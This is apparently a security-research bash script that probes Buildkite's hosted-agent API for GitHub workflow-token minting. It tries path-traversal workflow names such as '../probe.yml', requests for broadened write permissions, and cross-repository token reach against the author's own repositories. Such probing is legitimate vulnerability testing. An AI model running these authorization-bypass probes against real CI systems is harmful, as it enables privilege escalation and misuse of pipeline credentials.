#!/usr/bin/env bash
# Hosted-agent probe #3: workflow-policy source binding (is the workflow name confined to .github/workflows/)
# and token reach (contents read on own repo; scoping away from a private repo bound to another pipeline).
set -u
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent-edge.buildkite.com/v3}"
J="$BUILDKITE_JOB_ID"
T="$BUILDKITE_AGENT_ACCESS_TOKEN"
echo "RT-HOSTED3 job=$J agent=$BUILDKITE_AGENT_ID token_len=${#T}"
redact() { sed -E 's/("?(token|access_token)"?[[:space:]]*:[[:space:]]*")[^"]*"/\1<redacted>/g'; }
reach() { # label token
  local label="$1" tk="$2" gc
  [ -z "$tk" ] && { echo "REACH[$label] no-token"; return; }
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/ugbodagadave/bk-probe/contents/README.md" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "REACH[$label][own contents] http=$gc name=$(jq -r '.name // .message' /tmp/gh.body 2>/dev/null | head -c 80)"
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/ugbodagadave/hosted-agent-probe" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "REACH[$label][private other-pipeline repo] http=$gc $(jq -c '{full_name,private,message}' /tmp/gh.body 2>/dev/null | head -c 160)"
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/installation/repositories?per_page=100" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "REACH[$label][install-repos] http=$gc $(jq -c '{total_count,repos:[.repositories[]?.full_name]}' /tmp/gh.body 2>/dev/null | head -c 300)"
}
mint() {
  local label="$1" body="$2" code tk
  code=$(curl -sS -m 30 -o /tmp/rt.body -w '%{http_code}' -X POST "$EP/jobs/$J/github_workflow_access_token" \
    -H "Authorization: Token $T" -H 'Accept: application/json' -H 'Content-Type: application/json' -H 'User-Agent: buildkite-agent/api' --data "$body")
  echo "== $label http=$code"
  redact < /tmp/rt.body | head -c 700; echo
  tk=$(jq -r '.token // empty' /tmp/rt.body 2>/dev/null)
  [ -n "$tk" ] && [ "$tk" != "null" ] && reach "$label" "$tk"
}
echo "===== CONTROL + TOKEN REACH ====="
mint W0-own-read '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== WORKFLOW NAME CONFINEMENT ====="
mint W1-root-pol-yml '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"pol.yml","permissions":{"contents":"write"}}'
mint W2-path-prefixed '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":".github/workflows/probe.yml","permissions":{"contents":"read"}}'
mint W3-dotdot '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"../probe.yml","permissions":{"contents":"read"}}'
mint W4-nonexistent '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"zz-nope.yml","permissions":{"contents":"read"}}'
echo "===== POLICY WIDENING VIA DECLARED WORKFLOW (mechanism check) ====="
mint W5-broad-contents-write '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad.yml","permissions":{"contents":"write"}}'
mint W6-broad-actions-write '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad.yml","permissions":{"actions":"write"}}'
mint W7-broad-packages-write '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad.yml","permissions":{"packages":"write"}}'
echo "===== DONE ====="
rm -f /tmp/rt.body /tmp/gh.body
